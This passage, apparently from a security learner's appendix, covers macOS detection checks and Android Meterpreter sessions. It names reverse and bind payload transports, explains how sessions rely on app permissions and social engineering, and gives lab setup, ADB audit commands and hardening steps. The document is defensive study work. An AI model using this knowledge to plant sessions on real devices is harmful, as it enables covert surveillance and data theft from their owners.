- **Firewall on, stealth on.** `socketfilterfw` with stealth mode: the Mac does not answer ping or port scans, and every application that wants the network must be approved. Enable it with:

```
/usr/libexec/ApplicationFirewall/socketfilterfw --setglobalstate on
/usr/libexec/ApplicationFirewall/socketfilterfw --setstealthmode on
```

- **XProtect and MRT left alone and updated.** Apple's built-in malware removal runs silently and updates with the system. It is not a replacement for vigilance, but disabling it removes a free layer.
- **FileVault on.** A stolen or seized Mac with FileVault is a brick without the password; without it, the disk is readable by anyone with a screwdriver.
- **Automatic updates on for the operating system, off for the lab target only.** Production Macs patch promptly. Lab Macs patch never, by design, and never hold real data.
- **Application allowlisting via MDM where it exists.** Managed Macs can restrict which applications run at all. On an unmanaged Mac, the combination of Gatekeeper, SIP and a tight TCC list is the closest equivalent.

**My macOS detection checklist, in the order I run it on a suspect Mac**

1. `lsof -i -P -n | grep ESTABLISHED` — any outbound connection from a process that should not have one?
2. `log show --last 1h --predicate 'process == "syspolicyd"'` — did Gatekeeper allow or block anything unusual?
3. LaunchAgents and LaunchDaemons — anything I did not install?
4. TCC grants — anything with Full Disk Access that should not have it?
5. `log show --last 24h --predicate 'subsystem == "com.apple.TCC"'` — any denied access attempts, which are the sound of something pushing against the fence?
6. SIP and Gatekeeper status — still on, or did something turn them off?

A Mac that fails checks 1–3 and shows denied TCC attempts at 5 is a Mac worth isolating. Pull its network cable first, image it second, ask questions third.

---

## Part C — Android

### C.1 Payload families that target Android — names only

```
android/meterpreter/reverse_tcp        # reverse TCP transport
android/meterpreter/reverse_http       # reverse HTTP transport
android/meterpreter/reverse_https      # reverse HTTPS transport
android/meterpreter/bind_tcp           # bind TCP transport (target listens)
```

One family, four transports, one decisive constraint: the payload runs inside an application package, as an app. Everything in C.2 follows from that sentence. `reverse_https` is the transport I expect to meet in the wild, because its traffic is indistinguishable from any other app talking to its server — and that is precisely why the detection section below starts at the network edge, not on the device.

### C.2 How an Android session differs from the others

An Android Meterpreter session is an app talking to a controller, and the operating system treats it as an app — nothing more, nothing less. That framing explains every difference:

- **The sandbox is the whole story.** Android runs each app under its own user ID, in its own sandbox, with only the permissions the app declared and the user granted. A session cannot read another app's data, cannot touch the system partition, and cannot see files outside its own storage unless a permission allows it. The Windows session's wide-open post-exploitation surface does not exist here; the Android session's reach is exactly the reach of its permissions.
- **Permissions are the privilege model.** There is no token to steal and no service to migrate into. What the session can do is decided at install time by the permission list and at runtime by the user's grants: contacts, SMS, location, camera, microphone, storage. A session in an app with no permissions granted is a session that can do almost nothing — which is why permission grants, not exploits, are the real target on Android.
- **Root changes everything and is almost never present.** On a rooted device the sandbox breaks and the session gains the run of the device. On a stock device it does not. I plan every Android test on the assumption that the target is not rooted, because a test that needs root to matter is a test that describes almost no real device.
- **The session is fragile by design.** Android kills background apps aggressively: Doze mode, battery optimization, app standby, and the user swiping the app away all end the session. A session that survives for hours on Android is a session in an app the user is actively using, or an app exempted from battery optimization — both of which are visible to anyone who looks at the battery settings.
- **The network is mobile.** An Android session may arrive over Wi-Fi, switch to mobile data mid-session, change IP address, and reconnect. Transports that tolerate reconnection survive; transports that do not, die at the first network change. Session stability on Android is a network property as much as a device property.
- **Delivery is the hard part.** A session needs the user to install and open the application package. That is a human step, not a technical one, and it is the reason Android work is dominated by social engineering rather than by remote exploitation. The operating system's defenses — Play Protect, unknown-sources blocking, permission prompts — all sit on that one step.

### C.3 Lab setup — Android as a target

- **Target: an emulator first.** Android Studio's emulator (AVD) is my default target: a virtual device I can snapshot, reset, and inspect at will, running on a host I own. I create an AVD matching the Android version I want to test against and keep its system image clean.
- **Target: a spare test device second.** A physical device that holds nothing I care about, has no accounts I use, and is factory-reset before and after the test. Never my daily phone, never a phone with my SIM card in it.
- **Attacker VM:** Kali Linux on the same network as the emulator or test device. For the emulator, the host-only network works; for a physical device, a dedicated Wi-Fi network that carries nothing else — a phone hotspot with no internet, or an isolated access point.
- **ADB for device management.** The Android Debug Bridge is how I talk to the target from the lab: listing devices, inspecting installed packages, pulling logs. It is a lab administration tool, and I keep it off any device I have not explicitly put into developer mode for the test.
- **Snapshots and rollback.** Emulator snapshots before the test, restore after. Physical devices get a factory reset. An Android lab that accumulates state is a lab that lies to me about what a fresh install looks like.
- **What I never do in the lab:** test against a phone I use daily, leave developer mode and ADB enabled on any device after the test, or connect the target to a network with real users on it. The lab is sealed or it is not a lab.

### C.4 Detecting and blocking Android sessions — the deep section

Android detection is split in two halves that rarely meet: what the device shows, and what the network shows. The device half is weak by design — the sandbox hides the session from other apps — so the network half carries most of the weight.

**Network indicators — what the wire shows**

- **An app talking to an unknown server, persistently.** A session holds a long-lived connection to its controller. On a network I control, that shows up as one device, one app, one destination, holding a connection open for hours. Legitimate apps sync in bursts; a session holds the line open.
- **HTTPS with no hostname, no certificate transparency, no page fetches.** A `reverse_https` session's TLS handshake goes to a bare IP or a fresh domain with no history. On a corporate or lab Wi-Fi network with TLS inspection, this is visible immediately. Without inspection, DNS logs still show it: one device resolving one strange name, over and over.
- **Traffic at odd hours.** A phone that talks to an unknown server at 3 a.m. while its owner sleeps is a phone worth looking at. Session check-ins do not keep office hours.
- **What to enforce on the network:** DNS logging on the lab or office Wi-Fi, an egress allow-list for managed devices, and TLS inspection on corporate Wi-Fi where policy allows it. A device that cannot reach an unknown server cannot hold a session.

**Device indicators — what the handset shows**

- **Permissions that do not match the app.** A flashlight app with SMS, contacts and location permissions is not a flashlight app. I audit permissions app by app, and the audit takes minutes:

```
# List installed packages on a lab device (ADB, lab use only)
adb devices
adb shell pm list packages -3

# Permissions granted to one package
adb shell dumpsys package com.example.app | grep -A30 'granted=true'

# Running services — what is alive right now
adb shell dumpsys activity services | grep -i 'com.example'
```

- **Battery and data usage that do not match behaviour.** A session holds a connection open and keeps the radio awake. In Settings → Battery, an app the user barely opens sitting near the top of the list is a red flag. Same for Settings → Data usage: an app with steady background data and no reason for it.
- **Unknown sources and sideloaded packages.** Settings → Security → Unknown sources off, always. Any package installed outside the Play Store gets a second look, and `pm list packages -3` shows every third-party package on the device — I compare it against what the user remembers installing.
- **Play Protect status.** Play Protect scans installed apps and warns about harmful ones. If it is off, that is a finding by itself; if it flagged something, that is the answer.
- **Device admin apps.** Settings → Security → Device admin apps. A session that wants to resist uninstallation asks for device admin. Anything there that the user did not deliberately enable gets removed.
- **Accessibility services.** An app with accessibility access can read the screen and inject input. It is the most powerful permission on Android and the most abused. Audit it the same way: anything the user does not recognize gets revoked.

**Blocking and hardening — what stops the session from ever landing**

- **Unknown sources off, always, on every device.** The single most effective Android control. A package that cannot be installed cannot become a session.
- **Play Protect on, and its warnings obeyed.** It is free, it is on by default, and turning it off is a decision that should need a reason.
- **Permissions granted one at a time, on demand.** Android's runtime permissions exist so the user can say no. Say no. An app that asks for contacts, SMS and location at install time is an app that has already told me what it wants.
- **Keep the device patched.** Monthly security patches close the local vulnerabilities that turn a limited session into a rooted one. An unpatched phone is the Android equivalent of an unpatched Windows server.
- **Managed devices: Android Enterprise.** A work profile separates work apps and data from personal apps, and the administrator can block sideloading, enforce Play Protect, and push patches. On a device that holds company data, unmanaged is unacceptable.
- **Battery optimization left on.** Exempting an app from battery optimization is what lets a session survive in the background. The exemption list is short and I review it: Settings → Battery → Battery optimization → All apps → anything set to "Don't optimize" that should not be.
- **Verify the app before installing.** Play Store listing, developer name, install count, reviews, requested permissions. A package with a thousand installs and a permission list longer than its description is not worth the risk.
- **Network controls on managed Wi-Fi.** Devices on corporate Wi-Fi go through the same egress filtering and DNS logging as any workstation. Android is not exempt from network policy because it fits in a pocket.

**My Android detection checklist, in the order I run it on a suspect device**

1. Settings → Battery — any app with high usage the user barely opens?
2. Settings → Data usage — any app with steady background data and no reason for it?
3. `adb shell pm list packages -3` — any package the user does not recognize?
4. Settings → Security → Device admin apps and Accessibility — anything enabled that should not be?
5. Play Protect — on, and has it flagged anything?
6. DNS logs for the device — any repeated resolution of an unknown name, especially at night?
7. Battery optimization exemptions — anything set to "Don't optimize" that should not be?

A device that fails checks 1–3 and shows unknown DNS resolutions at 6 is a device worth factory-resetting after evidence is preserved. Pull it off the network first, preserve what matters second, wipe it third.

---

## What the defender sees across all three

The three parts share one pattern, and it is the pattern I want to remember from this appendix. A Meterpreter-style session is an outbound connection held open by a process that should not hold one, doing work its host application was never meant to do. Windows shows it in Sysmon and the firewall log. macOS shows it in the unified log and the TCC decisions. Android shows it in battery, data usage and DNS. The tooling differs; the shape is the same.

Three rules follow from that shape, and they hold on every operating system in this appendix:

1. **Watch outbound connections, not inbound ones.** The session calls home. The firewall rule that matters is the egress rule.
2. **Watch what processes do, not what files exist.** The session lives in memory and in process behaviour. File scanning is the weakest layer against it.
3. **Least privilege is the prevention.** A Windows service running as SYSTEM, a Mac app with Full Disk Access, an Android app with every permission granted — each one is a session waiting for a reason. Shrink the privilege and the session shrinks with it.

## Lab rules for this appendix

- Every target in this appendix is a machine or device I own, on a network I control, with written permission recorded before the test starts.
- Every lab is sealed: host-only networking, no bridge to a real network, no internet for the target.
- Every test starts from a snapshot and ends with a restore or a factory reset.
- Nothing in this appendix is a reason to test a system I do not own. The detection sections exist so I can recognize these sessions when I am defending, and the lab sections exist so I can practice that recognition safely.

## Sources I learned from

- Official Metasploit documentation — docs.metasploit.com (payload and session reference)
- Metasploit Unleashed by OffSec (framework structure and lab discipline)
- HackTricks (Windows, macOS and Android session behaviour and detection)
- Microsoft Learn — Sysmon, Windows Defender Firewall, Credential Guard, Attack Surface Reduction rules
- Apple Platform Security guide and Apple Support — Gatekeeper, SIP, TCC, XProtect
- Android Developers and Android Enterprise documentation — permissions, Play Protect, work profiles
- SANS and MITRE ATT&CK (defensive detection patterns for in-memory sessions and persistence)
